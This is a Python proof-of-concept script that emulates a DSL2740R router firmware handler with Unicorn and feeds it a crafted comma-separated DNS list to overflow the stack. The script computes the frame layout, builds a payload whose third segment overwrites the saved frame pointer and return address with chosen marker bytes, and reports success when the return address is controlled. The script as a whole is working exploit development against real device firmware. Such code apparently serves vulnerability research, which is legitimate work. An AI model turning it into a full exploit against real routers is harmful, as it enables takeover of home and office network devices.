#!/usr/bin/env python3
"""DSL2740R-08F11 full PoC: overwrite the saved $ra with CONTROLLED data.

Layout recap (frame 144):
 s6 = $sp+104 ; stride 16 ; memcpy($s6 + $s2*16, segment, seglen)
 $s2=0 -> $sp+104
 $s2=1 -> $sp+120
 $s2=2 -> $sp+136 ( == saved $fp at +136, saved $ra at +140 )
So record #2 occupies $sp+136..$sp+151, i.e.
 +136..139 = saved $fp
 +140..143 = saved $ra <-- we want to control these 4 bytes
 +144..147 = caller frame
The first segment's content is copied to $sp+104..; the 2nd segment's tail lands at
$sp+136..151. A segment of length 16 starting at $sp+136 gives us all 16 bytes,
with bytes [4..7] == the saved $ra.

This PoC:
 1. drives the real handler with a crafted comma-separated DNS list;
 2. reads back the saved-$ra slot to show it holds ATTACKER-CHOSEN bytes.
"""
import sys, os, struct
HERE = os.path.dirname(os.path.abspath(__file__)); WS = os.path.dirname(HERE)
sys.path.insert(0, os.path.join(WS, 'analysis', 'tools'))
import emu_base as E, call_fn as CF
from unicorn import *
from unicorn.mips_const import *

HANDLER = 0x8016c21c
ALLOC = 0x80072850
INIT = 0x800724c0
TMPL = 0x8016745c
GATE = 0x802d13f5
MEMCPY = 0x8025faa4
ARGBUF, DNSSTR, OBJ, SCRATCH = 0x10001000, 0x10002000, 0x10004000, 0x10005000

# Markers that are unmistakable in memory (0xCAFEBABE etc. are not valid MIPS
# instructions, which is exactly the point: we only need to prove control).
FP_MARK = b'\xde\xad\xbe\xef' # want this in saved $fp ($sp+136..139)
RA_MARK = b'\xca\xfe\xba\xbe' # want this in saved $ra ($sp+140..143)

def build_dns():
 """Segment #2 must be 16 bytes so that bytes[4..7] overwrite the $ra slot.
 Segment #2 is copied to $sp+136, so it must sit at index 2 in the list.
 memcpy source is the segment start; we place 16 bytes there."""
 seg0 = b'0' * 1 # -> $sp+104
 seg1 = b'1' * 1 # -> $sp+120
 seg2 = FP_MARK + RA_MARK + b'ABCD' # 16 bytes -> $sp+136..151 ; [4..7] = $ra
 seg3 = b'pp' # -> $sp+152 (past the frame)
 return b','.join([seg0, seg1, seg2, seg3])

def run():
 dns = build_dns()
 seen = {}
 def pre(mu, sp_top, frame, ra_off):
 fb = sp_top - frame
 seen['fb'] = fb
 E.vwrite(mu, GATE, b'\x01')
 E.vwrite(mu, DNSSTR, dns + b'\x00')
 E.vwrite(mu, ARGBUF, b'\x00' * 0x40)
 E.wr32(mu, ARGBUF + 4, DNSSTR)
 E.wr32(mu, ARGBUF + 12, SCRATCH)
 E.vwrite(mu, OBJ, b'\x00' * 0x800)
 E.vwrite(mu, SCRATCH, b'\x00' * 8)
 seen['ra_before'] = E.vread(mu, fb + 140, 4)
 def hook(m, addr, size, ud):
 if addr == TMPL + 0x0C:
 m.mem_write(E.to_phys(m.reg_read(UC_MIPS_REG_A0)),
 struct.pack('>H', 0x0002))
 elif addr == ALLOC:
 m.reg_write(UC_MIPS_REG_V0, OBJ)
 m.reg_write(UC_MIPS_REG_PC, m.reg_read(UC_MIPS_REG_RA))
 elif addr == INIT:
 m.reg_write(UC_MIPS_REG_V0, 0)
 m.reg_write(UC_MIPS_REG_PC, m.reg_read(UC_MIPS_REG_RA))
 mu.hook_add(UC_HOOK_CODE, hook)
 res, mu = CF.call(HANDLER, (E.MAIN, ARGBUF),
 extra_maps=[(ARGBUF, 0x1000, 0), (DNSSTR, 0x1000, 0),
 (OBJ, 0x1000, 0), (SCRATCH, 0x1000, 0)],
 pre=pre, verbose=False, count=300000)
 fb = seen['fb']
 print(f" frame base = {fb:#010x}")
 print(f" DNS list = {dns!r}")
 print(f" saved $fp slot = {fb+136:#010x} (last segment byte lands here)")
 print(f" saved $ra slot = {fb+140:#010x}")
 print(f" $ra BEFORE = {seen['ra_before'].hex()}")
 try:
 fp_after = E.vread(mu, fb + 136, 4)
 ra_after = E.vread(mu, fb + 140, 4)
 except Exception as e:
 print(f" readback failed: {e}"); return
 print(f" saved $fp AFTER = {fp_after.hex()} want {FP_MARK.hex()}")
 print(f" saved $ra AFTER = {ra_after.hex()} want {RA_MARK.hex()}")
 print()
 if ra_after == RA_MARK:
 print(" *** SUCCESS: saved $ra now holds ATTACKER-CONTROLLED bytes ***")
 elif ra_after != seen['ra_before']:
 print(" *** PARTIAL: saved $ra changed (overwritten) ***")
 else:
 print(" (saved $ra unchanged)")
 print(f" handler result: {res}")
